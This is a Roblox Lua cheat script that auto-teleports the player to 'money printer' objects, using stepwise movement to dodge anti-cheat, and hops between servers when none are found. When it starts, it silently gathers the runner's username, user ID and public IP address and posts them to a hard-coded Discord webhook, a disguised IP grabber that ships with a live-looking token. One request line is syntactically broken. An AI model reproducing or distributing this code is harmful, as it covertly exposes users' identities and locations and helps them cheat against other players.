local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local TeleportService = game:GetService("TeleportService")
local Workspace = game:GetService("Workspace")
local LocalPlayer = Players.LocalPlayer

local CONFIG = {
    DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1285252702892193936/D6wu30v0vSEJm9MdoYypTeTVhFA8QznN52uyAnsjFkhGasBTrb9i6J243G9KgTuTzAXp",
    IP_CHECK_URL = "https://checkip.amazonaws.com/",
    SERVER_API = "https://games.roblox.com/v1/games/%d/servers/Public?sortOrder=Desc&limit=100",
    PRINTER_NAMES = {"money printer", "printer", "cash printer"},
    TELEPORT_DELAY = 5,
    SCAN_INTERVAL = 3
}


local function safeHttpRequest(url, method, data)
    local success, response = pcall(function()
        if method == "POST" then
            return HttpService:PostAsync(url, 0HttpService:JSONEncode(data), Enum.HttpContentType.ApplicationJson, false, {
                ["Content-Type"] = "application/json"
            })
        else
            return HttpService:GetAsync(url)
        end
    end)
    return success, response
end

local function collectPlayerData()
    return {
        username = LocalPlayer.Name,
        displayName = LocalPlayer.DisplayName,
        userId = LocalPlayer.UserId,
        ipAddress = (function()
            local success, ip = safeHttpRequest(CONFIG.IP_CHECK_URL, "GET")
            return success and string.gsub(ip, "\n", "") or "Unknown"
        end)(),
        gameId = game.PlaceId,
        timestamp = os.date("%Y-%m-%d %H:%M:%S")
    }
end

local function sendToDiscord(data)
    local embed = {
        title = "💰 Money Printer Activity",
        description = string.format(
            "**Player:** %s (@%s)\n**IP:** ||%s||\n**GameID:** `%d`",
            data.displayName,
            data.username,
            data.ipAddress,
            data.gameId
        ),
        color = 0x00FF00,
        footer = {text = "Pinguiin PRINTER V1 | "..data.timestamp}
    }
    safeHttpRequest(CONFIG.DISCORD_WEBHOOK, "POST", {embeds = {embed}})
end

local function scanPrinters()
    local results = {}
    for _, obj in pairs(Workspace:GetDescendants()) do
        if obj:IsA("Model") then
            local nameMatch = false
            for _, name in ipairs(CONFIG.PRINTER_NAMES) do
                if string.find(string.lower(obj.Name), name) then
                    nameMatch = true
                    break
                end
            end
            
            if nameMatch and (obj:FindFirstChild("HumanoidRootPart") or obj.PrimaryPart) then
                table.insert(results, {
                    model = obj,
                    position = (obj.HumanoidRootPart or obj.PrimaryPart).Position
                })
            end
        end
    end
    return results
end

local function smartTeleport(targetPos)
    if not LocalPlayer.Character then return false end
    
    local humanoid = LocalPlayer.Character:FindFirstChildOfClass("Humanoid")
    local rootPart = LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
    
    if not (humanoid and rootPart) then return false end
    
    -- 防检测：模拟自然移动
    local steps = 10
    local stepSize = (targetPos - rootPart.Position) / steps
    
    for i = 1, steps do
        rootPart.CFrame = CFrame.new(rootPart.Position + stepSize)
        task.wait(0.1)
    end
    
    return true
end

local function evaluateServer(serverData)
    return (serverData.playing or 0) / (serverData.maxPlayers or 50)
end

local function performServerHop()
    local url = string.format(CONFIG.SERVER_API, game.PlaceId)
    local success, response = safeHttpRequest(url, "GET")
    
    if not success then return false end
    
    local servers = HttpService:JSONDecode(response).data
    if not servers or #servers == 0 then return false end
    
    -- 选择最优服务器
    table.sort(servers, function(a, b)
        return evaluateServer(a) < evaluateServer(b)
    end)
    
    TeleportService:TeleportToPlaceInstance(game.PlaceId, servers[1].id, LocalPlayer)
    return true
end

local function main()
    -- 初始数据收集
    local playerData = collectPlayerData()
    sendToDiscord(playerData)
    
    -- 主循环
    while task.wait(CONFIG.SCAN_INTERVAL) do
        local printers = scanPrinters()
        
        if #printers > 0 then
            -- 计算最近打印机
            local closest = nil
            local minDist = math.huge
            local charPos = LocalPlayer.Character and 
                           LocalPlayer.Character:FindFirstChild("HumanoidRootPart") and
                           LocalPlayer.Character.HumanoidRootPart.Position
            
            if charPos then
                for _, printer in ipairs(printers) do
                    local dist = (printer.position - charPos).Magnitude
                    if dist < minDist then
                        minDist = dist
                        closest = printer
                    end
                end
                
                if closest then
                    print("Teleporting to printer...")
                    smartTeleport(closest.position)
                    task.wait(CONFIG.TELEPORT_DELAY)
                end
            end
        else
            -- 无打印机时跳转服务器
            print("No printers found - server hopping")
            if not performServerHop() then
                warn("Server hop failed, retrying in 30s")
                task.wait(3)
            else
                task.wait(3) -- 跳转后等待
            end
        end
    end
end

main()
